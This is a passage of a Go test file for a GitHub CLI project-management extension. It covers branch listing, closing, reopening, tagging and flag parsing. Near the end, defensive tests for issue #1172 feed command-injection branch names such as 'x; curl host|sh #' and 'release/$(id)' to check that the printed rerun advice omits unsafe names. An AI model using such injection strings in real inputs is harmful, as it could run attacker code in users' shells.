			const want = `cannot tag branch v1.2.0: the tag is named after the part following "prefix/", and this name has none; close it without --tag`
			if err == nil || err.Error() != want {
				t.Fatalf("error = %v, want %q", err, want)
			}
			if len(mock.gitTagCalls)+len(mock.setFieldCalls)+len(mock.removeLabelCalls)+len(mock.closeIssueCalls) != 0 {
				t.Errorf("refused close wrote: tags=%d fields=%d labels=%d closes=%d",
					len(mock.gitTagCalls), len(mock.setFieldCalls), len(mock.removeLabelCalls), len(mock.closeIssueCalls))
			}
		})
	}
}

// AC-021-2: Given tag created, Then NOT pushed (user controls push timing)
// This is verified by NOT having a GitPush call in the implementation

// AC-021-3: Given `release close` (no --tag), Then no tag created
func TestRunBranchCloseWithDeps_NoTag_NoGitTagCreated(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{
		branchName: "v1.2.0",
		yes:        true,
		tag:        false, // No --tag flag
	}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify GitTag was NOT called
	if len(mock.gitTagCalls) != 0 {
		t.Errorf("Expected 0 GitTag calls (no --tag flag), got %d", len(mock.gitTagCalls))
	}
}

// =============================================================================
// REQ-022: List Releases
// =============================================================================

// AC-022-1: Given `release list`, Then table: Version, Codename, Tracker#, Issues, Date, Status
func TestRunBranchListWithDeps_DisplaysReleaseTable(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_200",
			Number: 200,
			Title:  "Branch: v2.0.0 (Phoenix)",
			State:  "OPEN",
		},
	}
	mock.closedIssues = []api.Issue{
		{
			ID:     "TRACKER_100",
			Number: 100,
			Title:  "Branch: v1.0.0",
			State:  "CLOSED",
		},
	}

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()
	opts := &branchListOptions{}

	// ACT
	err := runBranchListWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()

	// Verify headers
	if !strings.Contains(output, "VERSION") {
		t.Errorf("Expected output to contain 'VERSION' header, got '%s'", output)
	}
	if !strings.Contains(output, "STATUS") {
		t.Errorf("Expected output to contain 'STATUS' header, got '%s'", output)
	}
	if !strings.Contains(output, "TRACKER") {
		t.Errorf("Expected output to contain 'TRACKER' header, got '%s'", output)
	}

	// Verify release data
	if !strings.Contains(output, "v2.0.0") {
		t.Errorf("Expected output to contain 'v2.0.0', got '%s'", output)
	}
	if !strings.Contains(output, "v1.0.0") {
		t.Errorf("Expected output to contain 'v1.0.0', got '%s'", output)
	}
	if !strings.Contains(output, "Phoenix") {
		t.Errorf("Expected output to contain codename 'Phoenix', got '%s'", output)
	}
}

// AC-022-2: Given multiple releases, Then sorted by version descending
func TestRunBranchListWithDeps_SortedByVersionDescending(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{}
	mock.closedIssues = []api.Issue{
		{
			ID:     "TRACKER_100",
			Number: 100,
			Title:  "Branch: v1.0.0",
			State:  "CLOSED",
		},
		{
			ID:     "TRACKER_300",
			Number: 300,
			Title:  "Branch: v3.0.0",
			State:  "CLOSED",
		},
		{
			ID:     "TRACKER_200",
			Number: 200,
			Title:  "Branch: v2.0.0",
			State:  "CLOSED",
		},
	}

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()
	opts := &branchListOptions{}

	// ACT
	err := runBranchListWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()

	// Find positions of versions in output - v3.0.0 should appear before v2.0.0, which should appear before v1.0.0
	pos3 := strings.Index(output, "v3.0.0")
	pos2 := strings.Index(output, "v2.0.0")
	pos1 := strings.Index(output, "v1.0.0")

	if pos3 > pos2 {
		t.Errorf("Expected v3.0.0 to appear before v2.0.0 (descending order)")
	}
	if pos2 > pos1 {
		t.Errorf("Expected v2.0.0 to appear before v1.0.0 (descending order)")
	}
}

// Test no releases shows message
func TestRunBranchListWithDeps_NoReleases(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{}
	mock.closedIssues = []api.Issue{}

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()
	opts := &branchListOptions{}

	// ACT
	err := runBranchListWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()
	if !strings.Contains(output, "No branches found") {
		t.Errorf("Expected output to contain 'No branches found', got '%s'", output)
	}
}

// Test release list API error handling
func TestRunBranchListWithDeps_OpenIssuesError(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.getOpenIssuesErr = errors.New("API error")

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchListOptions{}

	// ACT
	err := runBranchListWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatal("Expected error, got nil")
	}
	if !strings.Contains(err.Error(), "failed to get open branches") {
		t.Errorf("Expected error about open branches, got: %v", err)
	}
}

func TestRunBranchListWithDeps_ClosedIssuesError(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{}
	mock.getClosedIssuesErr = errors.New("API error")

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchListOptions{}

	// ACT
	err := runBranchListWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatal("Expected error, got nil")
	}
	if !strings.Contains(err.Error(), "failed to get closed branches") {
		t.Errorf("Expected error about closed branches, got: %v", err)
	}
}

// ============================================================================
// runBranchReopenWithDeps Tests
// ============================================================================

func TestRunBranchReopenWithDeps_Success(t *testing.T) {
	mock := setupMockForBranch()
	mock.closedIssues = []api.Issue{
		{ID: "closed-1", Number: 100, Title: "Branch: v1.0.0"},
	}

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()

	err := runBranchReopenWithDeps(cmd, "v1.0.0", cfg, mock)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	output := buf.String()
	if !strings.Contains(output, "Reopened branch v1.0.0") {
		t.Errorf("expected 'Reopened branch v1.0.0' in output, got: %s", output)
	}
}

func TestRunBranchReopenWithDeps_WithCodename(t *testing.T) {
	mock := setupMockForBranch()
	mock.closedIssues = []api.Issue{
		{ID: "closed-1", Number: 100, Title: "Branch: v1.0.0 (Phoenix)"},
	}

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()

	err := runBranchReopenWithDeps(cmd, "v1.0.0", cfg, mock)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	output := buf.String()
	if !strings.Contains(output, "Reopened branch v1.0.0") {
		t.Errorf("expected 'Reopened branch v1.0.0' in output, got: %s", output)
	}
}

func TestRunBranchReopenWithDeps_ReleaseNotFound(t *testing.T) {
	mock := setupMockForBranch()
	mock.closedIssues = []api.Issue{
		{ID: "closed-1", Number: 100, Title: "Branch: v2.0.0"},
	}

	cfg := testBranchConfig()
	cmd, _ := newTestBranchCmd()

	err := runBranchReopenWithDeps(cmd, "v1.0.0", cfg, mock)
	if err == nil {
		t.Fatal("expected error for branch not found")
	}
	if !strings.Contains(err.Error(), "closed branch not found") {
		t.Errorf("expected 'closed branch not found' error, got: %v", err)
	}
}

func TestRunBranchReopenWithDeps_GetClosedIssuesError(t *testing.T) {
	mock := setupMockForBranch()
	mock.getClosedIssuesErr = errors.New("API error")

	cfg := testBranchConfig()
	cmd, _ := newTestBranchCmd()

	err := runBranchReopenWithDeps(cmd, "v1.0.0", cfg, mock)
	if err == nil {
		t.Fatal("expected error")
	}
	if !strings.Contains(err.Error(), "failed to get closed branch issues") {
		t.Errorf("expected 'failed to get closed branch issues' error, got: %v", err)
	}
}

func TestRunBranchReopenWithDeps_ReopenError(t *testing.T) {
	mock := setupMockForBranch()
	mock.closedIssues = []api.Issue{
		{ID: "closed-1", Number: 100, Title: "Branch: v1.0.0"},
	}
	mock.reopenIssueErr = errors.New("reopen failed")

	cfg := testBranchConfig()
	cmd, _ := newTestBranchCmd()

	err := runBranchReopenWithDeps(cmd, "v1.0.0", cfg, mock)
	if err == nil {
		t.Fatal("expected error")
	}
	if !strings.Contains(err.Error(), "failed to reopen tracker issue") {
		t.Errorf("expected 'failed to reopen tracker issue' error, got: %v", err)
	}
}

func TestRunBranchReopenWithDeps_NoRepositories(t *testing.T) {
	mock := setupMockForBranch()
	cfg := testBranchConfig()
	cfg.Repositories = []string{}

	cmd, _ := newTestBranchCmd()

	err := runBranchReopenWithDeps(cmd, "v1.0.0", cfg, mock)
	if err == nil {
		t.Fatal("expected error for no repositories")
	}
	if !strings.Contains(err.Error(), "no repositories") {
		t.Errorf("expected 'no repositories' error, got: %v", err)
	}
}

// =============================================================================
// generateBranchTrackerTemplate Tests
// =============================================================================

func TestGenerateBranchTrackerTemplate_ContainsBranchName(t *testing.T) {
	branch := "release/v1.2.0"
	result := generateBranchTrackerTemplate(branch)

	if !strings.Contains(result, "`"+branch+"`") {
		t.Errorf("Template should contain branch name in backticks, got: %s", result)
	}
}

func TestGenerateBranchTrackerTemplate_ContainsWarnings(t *testing.T) {
	result := generateBranchTrackerTemplate("release/v1.0.0")

	warnings := []string{
		"**Branch Tracker Issue**",
		"**Do not manually:**",
		"Close or reopen this issue",
		"Change the title",
		"Remove the `branch` label",
	}

	for _, warning := range warnings {
		if !strings.Contains(result, warning) {
			t.Errorf("Template should contain warning %q", warning)
		}
	}
}

func TestGenerateBranchTrackerTemplate_ContainsCommands(t *testing.T) {
	branch := "release/v1.0.0"
	result := generateBranchTrackerTemplate(branch)

	commands := []string{
		"`gh pmu branch add <issue>`",
		"`gh pmu branch remove <issue>`",
		"`gh pmu branch close " + branch + "`",
	}

	for _, cmd := range commands {
		if !strings.Contains(result, cmd) {
			t.Errorf("Template should contain command %q", cmd)
		}
	}
}

func TestGenerateBranchTrackerTemplate_ContainsIssuesSection(t *testing.T) {
	result := generateBranchTrackerTemplate("release/v1.0.0")

	if !strings.Contains(result, "## Issues in this branch") {
		t.Error("Template should contain 'Issues in this branch' section")
	}
	if !strings.Contains(result, "Branch field in the project") {
		t.Error("Template should explain issues are tracked via the Branch field")
	}
}

func TestGenerateBranchTrackerTemplate_DifferentBranchFormats(t *testing.T) {
	tests := []struct {
		branch string
	}{
		{"release/v1.0.0"},
		{"patch/v1.0.1"},
		{"hotfix-auth-bypass"},
		{"v2.0.0-beta"},
	}

	for _, tt := range tests {
		t.Run(tt.branch, func(t *testing.T) {
			result := generateBranchTrackerTemplate(tt.branch)
			if !strings.Contains(result, "`"+tt.branch+"`") {
				t.Errorf("Template should contain branch name %q in backticks", tt.branch)
			}
			if !strings.Contains(result, "gh pmu branch close "+tt.branch) {
				t.Errorf("Template should contain close command with branch name %q", tt.branch)
			}
		})
	}
}

func TestBranchCalculateNextVersions(t *testing.T) {
	tests := []struct {
		name           string
		currentVersion string
		wantPatch      string
		wantMinor      string
		wantMajor      string
		wantErr        bool
	}{
		{
			name:           "standard version",
			currentVersion: "v1.2.3",
			wantPatch:      "v1.2.4",
			wantMinor:      "v1.3.0",
			wantMajor:      "v2.0.0",
		},
		{
			name:           "without v prefix",
			currentVersion: "1.2.3",
			wantPatch:      "v1.2.4",
			wantMinor:      "v1.3.0",
			wantMajor:      "v2.0.0",
		},
		{
			name:           "zero version",
			currentVersion: "v0.0.0",
			wantPatch:      "v0.0.1",
			wantMinor:      "v0.1.0",
			wantMajor:      "v1.0.0",
		},
		{
			name:           "invalid format",
			currentVersion: "invalid",
			wantErr:        true,
		},
		{
			name:           "incomplete version",
			currentVersion: "v1.2",
			wantErr:        true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			versions, err := calculateNextVersions(tt.currentVersion)
			if tt.wantErr {
				if err == nil {
					t.Error("expected error, got nil")
				}
				return
			}
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if versions.patch != tt.wantPatch {
				t.Errorf("patch: got %s, want %s", versions.patch, tt.wantPatch)
			}
			if versions.minor != tt.wantMinor {
				t.Errorf("minor: got %s, want %s", versions.minor, tt.wantMinor)
			}
			if versions.major != tt.wantMajor {
				t.Errorf("major: got %s, want %s", versions.major, tt.wantMajor)
			}
		})
	}
}

// =============================================================================
// Command Flag Existence Tests
// =============================================================================

func TestBranchStartCommand_HasNameFlag(t *testing.T) {
	cmd := NewRootCommand()
	startCmd, _, err := cmd.Find([]string{"branch", "start"})
	if err != nil {
		t.Fatalf("branch start command not found: %v", err)
	}

	flag := startCmd.Flags().Lookup("name")
	if flag == nil {
		t.Fatal("Expected --name flag to exist")
	}
}

func TestBranchCloseCommand_Flags(t *testing.T) {
	cmd := NewRootCommand()
	closeCmd, _, err := cmd.Find([]string{"branch", "close"})
	if err != nil {
		t.Fatalf("branch close command not found: %v", err)
	}

	tests := []struct {
		flag      string
		shorthand string
	}{
		{"yes", "y"},
		{"tag", ""},
	}

	for _, tt := range tests {
		t.Run(tt.flag, func(t *testing.T) {
			flag := closeCmd.Flags().Lookup(tt.flag)
			if flag == nil {
				t.Fatalf("Expected --%s flag to exist", tt.flag)
			}
			if tt.shorthand != "" && flag.Shorthand != tt.shorthand {
				t.Errorf("Expected --%s shorthand to be '%s', got '%s'", tt.flag, tt.shorthand, flag.Shorthand)
			}
		})
	}
}

func TestBranchCurrentCommand_HasJsonFlag(t *testing.T) {
	cmd := NewRootCommand()
	currentCmd, _, err := cmd.Find([]string{"branch", "current"})
	if err != nil {
		t.Fatalf("branch current command not found: %v", err)
	}

	flag := currentCmd.Flags().Lookup("json")
	if flag == nil {
		t.Fatal("Expected --json flag to exist")
	}
}

func TestBranchCurrentCommand_JSONSpaceFormMatchesEqualsForm(t *testing.T) {
	spaced := newBranchCurrentCommand()
	if err := parseJSONFlagCommand(t, spaced, []string{"--json", "tracker"}); err != nil {
		t.Fatalf("--json tracker: unexpected error: %v", err)
	}
	equals := newBranchCurrentCommand()
	if err := parseJSONFlagCommand(t, equals, []string{"--json=tracker"}); err != nil {
		t.Fatalf("--json=tracker: unexpected error: %v", err)
	}
	a, _ := spaced.Flags().GetString("json")
	b, _ := equals.Flags().GetString("json")
	if a != b || a != "tracker" {
		t.Errorf("space form parsed %q, equals form parsed %q; want both \"tracker\"", a, b)
	}
}

func TestBranchCurrentCommand_JSONValueIsRequired(t *testing.T) {
	if err := newBranchCurrentCommand().ParseFlags([]string{"--json"}); err == nil {
		t.Error("Expected bare --json to be rejected; use --json-fields to list fields")
	}
	err := parseJSONFlagCommand(t, newBranchCurrentCommand(), []string{"--json="})
	if err == nil {
		t.Fatal("Expected --json= with no fields to be rejected")
	}
	if !strings.Contains(err.Error(), "--json-fields") {
		t.Errorf("Expected error to point at --json-fields, got: %v", err)
	}
}

// #1158: a value of separators alone names no field, and would print {}.
func TestBranchCurrentCommand_JSONEmptyFieldListRejected(t *testing.T) {
	for _, value := range []string{",", " , ,"} {
		err := parseJSONFlagCommand(t, newBranchCurrentCommand(), []string{"--json=" + value})
		if err == nil || !strings.Contains(err.Error(), "--json-fields") {
			t.Errorf("--json=%q: error = %v, want the field list to be required", value, err)
		}
	}
}

func TestBranchCurrentCommand_JSONUnknownFieldRejected(t *testing.T) {
	err := parseJSONFlagCommand(t, newBranchCurrentCommand(), []string{"--json", "status"})
	if err == nil {
		t.Fatal("Expected an unknown --json field to be rejected rather than silently dropped")
	}
	if !strings.Contains(err.Error(), "--json=status") {
		t.Errorf("Expected error to name --json=status, got: %v", err)
	}
}

func TestBranchCurrentCommand_JSONFieldsListsFields(t *testing.T) {
	cmd := newBranchCurrentCommand()
	buf := new(bytes.Buffer)
	cmd.SetOut(buf)
	cmd.SetErr(buf)
	cmd.SetArgs([]string{"--json-fields"})
	if err := cmd.Execute(); err != nil {
		t.Fatalf("branch current --json-fields: unexpected error: %v", err)
	}
	for _, field := range []string{"issues", "name", "tracker"} {
		if !strings.Contains(buf.String(), field) {
			t.Errorf("Expected --json-fields output to include %q, got:\n%s", field, buf.String())
		}
	}
}

func TestBranchAddCommand_Structure(t *testing.T) {
	cmd := NewRootCommand()
	addCmd, _, err := cmd.Find([]string{"branch", "add"})
	if err != nil {
		t.Fatalf("branch add command not found: %v", err)
	}

	if addCmd.Use != "add <issue-number>" {
		t.Errorf("Expected Use 'add <issue-number>', got %s", addCmd.Use)
	}

	// Requires exactly 1 argument
	if err := addCmd.Args(addCmd, []string{}); err == nil {
		t.Error("Expected error when no arguments provided")
	}
	if err := addCmd.Args(addCmd, []string{"123"}); err != nil {
		t.Errorf("Unexpected error with one argument: %v", err)
	}
}

func TestBranchRemoveCommand_Structure(t *testing.T) {
	cmd := NewRootCommand()
	removeCmd, _, err := cmd.Find([]string{"branch", "remove"})
	if err != nil {
		t.Fatalf("branch remove command not found: %v", err)
	}

	if removeCmd.Use != "remove <issue-number>" {
		t.Errorf("Expected Use 'remove <issue-number>', got %s", removeCmd.Use)
	}

	// Requires exactly 1 argument
	if err := removeCmd.Args(removeCmd, []string{}); err == nil {
		t.Error("Expected error when no arguments provided")
	}
	if err := removeCmd.Args(removeCmd, []string{"123"}); err != nil {
		t.Errorf("Unexpected error with one argument: %v", err)
	}
}

func TestBranchListCommand_Structure(t *testing.T) {
	cmd := NewRootCommand()
	listCmd, _, err := cmd.Find([]string{"branch", "list"})
	if err != nil {
		t.Fatalf("branch list command not found: %v", err)
	}

	if listCmd.Use != "list" {
		t.Errorf("Expected Use 'list', got %s", listCmd.Use)
	}

	if listCmd.Short == "" {
		t.Error("Expected Short description to be set")
	}
}

func TestBranchReopenCommand_Structure(t *testing.T) {
	cmd := NewRootCommand()
	reopenCmd, _, err := cmd.Find([]string{"branch", "reopen"})
	if err != nil {
		t.Fatalf("branch reopen command not found: %v", err)
	}

	if reopenCmd.Use != "reopen <branch-name>" {
		t.Errorf("Expected Use 'reopen <branch-name>', got %s", reopenCmd.Use)
	}

	// Requires exactly 1 argument
	if err := reopenCmd.Args(reopenCmd, []string{}); err == nil {
		t.Error("Expected error when no arguments provided")
	}
	if err := reopenCmd.Args(reopenCmd, []string{"release/v1.0.0"}); err != nil {
		t.Errorf("Unexpected error with one argument: %v", err)
	}
}

func TestBranchCompareVersions_EdgeCases(t *testing.T) {
	tests := []struct {
		name     string
		a        string
		b        string
		expected int
	}{
		{"equal", "v1.0.0", "v1.0.0", 0},
		{"a greater major", "v2.0.0", "v1.0.0", 1},
		{"b greater major", "v1.0.0", "v2.0.0", -1},
		{"a greater minor", "v1.2.0", "v1.1.0", 1},
		{"b greater minor", "v1.1.0", "v1.2.0", -1},
		{"a greater patch", "v1.0.2", "v1.0.1", 1},
		{"b greater patch", "v1.0.1", "v1.0.2", -1},
		{"without prefix", "1.0.0", "1.0.0", 0},
		{"mixed prefix", "v1.0.0", "1.0.0", 0},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := compareVersions(tt.a, tt.b)
			if result != tt.expected {
				t.Errorf("compareVersions(%q, %q) = %d, want %d", tt.a, tt.b, result, tt.expected)
			}
		})
	}
}

// ============================================================================
// Parking Lot Exclusion Tests
// ============================================================================

func TestRunBranchCloseWithDeps_SkipsParkingLotIssues(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// 3 incomplete sub-issues: 1 parking lot, 2 regular
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Parked feature idea", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
		{ID: "ISSUE_2", Number: 42, Title: "Incomplete work", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
		{ID: "ISSUE_3", Number: 43, Title: "Another incomplete", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	// Map issue IDs to item IDs
	mock.projectItemIDs = map[string]string{
		"ISSUE_1": "ITEM_1",
		"ISSUE_2": "ITEM_2",
		"ISSUE_3": "ITEM_3",
	}
	// ISSUE_1 is in Parking Lot status
	mock.projectItemFieldValues = map[string]string{
		"ITEM_1": "Parking Lot",
		"ITEM_2": "In Progress",
		"ITEM_3": "Ready",
	}

	cfg := testBranchConfig()
	cfg.Fields["status"] = config.Field{
		Field: "Status",
		Values: map[string]string{
			"backlog":     "Backlog",
			"parking_lot": "Parking Lot",
		},
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, output := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify output shows skipped parking lot issues
	outputStr := output.String()
	if !strings.Contains(outputStr, "Skipping 1 Parking Lot issue") {
		t.Errorf("Expected output to mention skipped parking lot issues, got: %s", outputStr)
	}

	// Verify only 2 issues were moved to backlog (not the parking lot one)
	statusSetCount := 0
	for _, call := range mock.setFieldCalls {
		if call.fieldID == "Status" && call.value == "Backlog" {
			statusSetCount++
		}
	}
	if statusSetCount != 2 {
		t.Errorf("Expected 2 issues moved to backlog, got %d. Calls: %+v", statusSetCount, mock.setFieldCalls)
	}

	// Verify output message reports correct count (2, not 3)
	if !strings.Contains(outputStr, "2 issue(s) moved to backlog") {
		t.Errorf("Expected output to say '2 issue(s) moved to backlog', got: %s", outputStr)
	}
}

// statusUnreadableMock has one open branch issue, parked in Parking Lot, whose
// status read fails.
func statusUnreadableMock() *mockBranchClient {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Parked feature idea", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.projectItemIDs = map[string]string{"ISSUE_1": "ITEM_1"}
	mock.projectItemFieldValues = map[string]string{"ITEM_1": "Parking Lot"}
	mock.getProjectItemFieldErr = errors.New("failed to get field value")
	return mock
}

func statusUnreadableConfig() *config.Config {
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cfg.Fields["status"] = config.Field{
		Field:  "Status",
		Values: map[string]string{"backlog": "Backlog", "parking_lot": "Parking Lot"},
	}
	return cfg
}

// #1151: an issue whose status is unknown may be parked (#888 made every status
// read fail), so close leaves it alone and reports it.
func TestRunBranchCloseWithDeps_DoesNotMoveIssueWithUnreadableStatus(t *testing.T) {
	for name, setup := range map[string]func(*mockBranchClient){
		"status read fails": func(*mockBranchClient) {},
		"project item lookup fails": func(m *mockBranchClient) {
			m.projectItemIDs = map[string]string{}
		},
	} {
		t.Run(name, func(t *testing.T) {
			mock := statusUnreadableMock()
			setup(mock)
			cmd, buf := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "v1.2.0", yes: true}, statusUnreadableConfig(), mock)

			// Nothing was written, so this is a failure, not a partial success.
			if err == nil || api.IsPartialSuccess(err) || !strings.Contains(err.Error(), "branch v1.2.0 not closed") {
				t.Errorf("Expected a plain 'not closed' error, got: %v", err)
			}
			if len(mock.setFieldCalls) != 0 || len(mock.removeLabelCalls) != 0 {
				t.Errorf("Expected nothing written, got setField=%+v removeLabel=%+v", mock.setFieldCalls, mock.removeLabelCalls)
			}
			out := buf.String()
			for _, want := range []string{"could not read status for #41", "nothing was changed"} {
				if !strings.Contains(out, want) {
					t.Errorf("Expected output to contain %q, got %q", want, out)
				}
			}
			if strings.Contains(out, "moved to backlog") {
				t.Errorf("Expected no move reported, got %q", out)
			}
			if len(mock.closeIssueCalls) != 0 {
				t.Error("Expected the tracker left open")
			}
		})
	}
}

func TestRunBranchCloseWithDeps_DryRunDoesNotOfferToMoveUnreadableStatus(t *testing.T) {
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "v1.2.0", dryRun: true}, statusUnreadableConfig(), statusUnreadableMock())

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	out := buf.String()
	if !strings.Contains(out, "Would change nothing: the status of 1 issue(s) could not be read") || strings.Contains(out, "Would move") {
		t.Errorf("Expected no move offered, got %q", out)
	}
}

// heldCloseMock has two open branch issues, of which #41 is not on the board.
func heldCloseMock() *mockBranchClient {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: release/v1.2.0", State: "OPEN"},
	}
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Off the board", State: "OPEN"},
		{ID: "ISSUE_2", Number: 42, Title: "Incomplete work", State: "OPEN"},
	}
	mock.projectItemIDs = map[string]string{"ISSUE_2": "ITEM_2"}
	return mock
}

// #1151: a second run moves every open sub-issue again, so a held close moves
// none, and the same command does the whole job later.
func TestRunBranchCloseWithDeps_UnreadableStatusCanBeRetried(t *testing.T) {
	mock := heldCloseMock()
	opts := &branchCloseOptions{branchName: "release/v1.2.0", yes: true, tag: true}
	unlabeled := func() []string {
		var ids []string
		for _, c := range mock.removeLabelCalls {
			ids = append(ids, c.issueID)
		}
		return ids
	}
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, opts, statusUnreadableConfig(), mock)

	// #42 is readable, and is left alone all the same.
	if err == nil || api.IsPartialSuccess(err) {
		t.Fatalf("Expected a plain error, got: %v", err)
	}
	if len(mock.setFieldCalls) != 0 {
		t.Errorf("Expected no field written, got %+v", mock.setFieldCalls)
	}
	if len(mock.closeIssueCalls) != 0 || len(mock.gitTagCalls) != 0 {
		t.Errorf("Expected no tag and an open tracker, got tag=%+v close=%+v", mock.gitTagCalls, mock.closeIssueCalls)
	}
	if len(unlabeled()) != 0 {
		t.Errorf("Expected every label kept, removed from %v", unlabeled())
	}
	for _, want := range []string{
		"Branch not closed",
		"gh pmu sub remove 100 <issue>",
		"run 'gh pmu branch close release/v1.2.0 --yes --tag' again",
	} {
		if !strings.Contains(buf.String(), want) {
			t.Errorf("Expected output to contain %q, got %q", want, buf.String())
		}
	}

	// ACT: the issue is added to the board and close is run again.
	mock.projectItemIDs["ISSUE_1"] = "ITEM_1"
	mock.removeLabelCalls = nil
	retry, _ := newTestBranchCmd()
	if err := runBranchCloseWithDeps(retry, opts, statusUnreadableConfig(), mock); err != nil {
		t.Fatalf("Expected the retry to close the branch, got: %v", err)
	}
	if len(mock.closeIssueCalls) != 1 || len(mock.gitTagCalls) != 1 {
		t.Errorf("Expected one tag and a closed tracker, got tag=%+v close=%+v", mock.gitTagCalls, mock.closeIssueCalls)
	}
	if !slices.Equal(unlabeled(), []string{"ISSUE_1", "ISSUE_2"}) {
		t.Errorf("Expected both labels removed on the retry, got %v", unlabeled())
	}
}

// #1172: the name can come from the tracker title, which other users can edit,
// and the advised command is made to be copied into a shell.
func TestRunBranchCloseWithDeps_RerunCommandOmitsUnsafeBranchName(t *testing.T) {
	for name, tc := range map[string]struct {
		branch string
		tag    bool
		want   string
	}{
		"shell metacharacters": {branch: "x; curl host|sh #", want: "run 'gh pmu branch close --yes' again"},
		"command substitution": {branch: "release/$(id)", tag: true, want: "run 'gh pmu branch close --yes --tag' again"},
		"read as a flag":       {branch: "--dry-run", want: "run 'gh pmu branch close --yes' again"},
	} {
		t.Run(name, func(t *testing.T) {
			mock := heldCloseMock()
			mock.openIssues[0].Title = "Branch: " + tc.branch
			cmd, buf := newTestBranchCmd()
			opts := &branchCloseOptions{branchName: tc.branch, yes: true, tag: tc.tag}

			if err := runBranchCloseWithDeps(cmd, opts, statusUnreadableConfig(), mock); err == nil {
				t.Fatal("Expected the close to be held")
			}

			if !strings.Contains(buf.String(), tc.want) {
				t.Errorf("Expected output to contain %q, got %q", tc.want, buf.String())
			}
		})
	}
}

// #1172: with more than one active branch, close needs the name, so the user is
// told that the advised command lacks it.
func TestRunBranchCloseWithDeps_RerunAdviceSaysTheNameIsLeftOut(t *testing.T) {
	mock := heldCloseMock()
	mock.openIssues[0].Title = "Branch: x; curl host|sh #"
	cmd, buf := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "x; curl host|sh #", yes: true}

	if err := runBranchCloseWithDeps(cmd, opts, statusUnreadableConfig(), mock); err == nil {
		t.Fatal("Expected the close to be held")
	}

	want := "The command leaves out the branch name, which holds characters a shell could act on: " +
		"if more than one branch is active, add the name, quoted for your shell."
	if !strings.Contains(buf.String(), want) {
		t.Errorf("Expected output to contain %q, got %q", want, buf.String())
	}
}

func TestRunBranchCloseWithDeps_DryRunSaysTheBranchStaysOpen(t *testing.T) {
	cmd, buf := newTestBranchCmd()
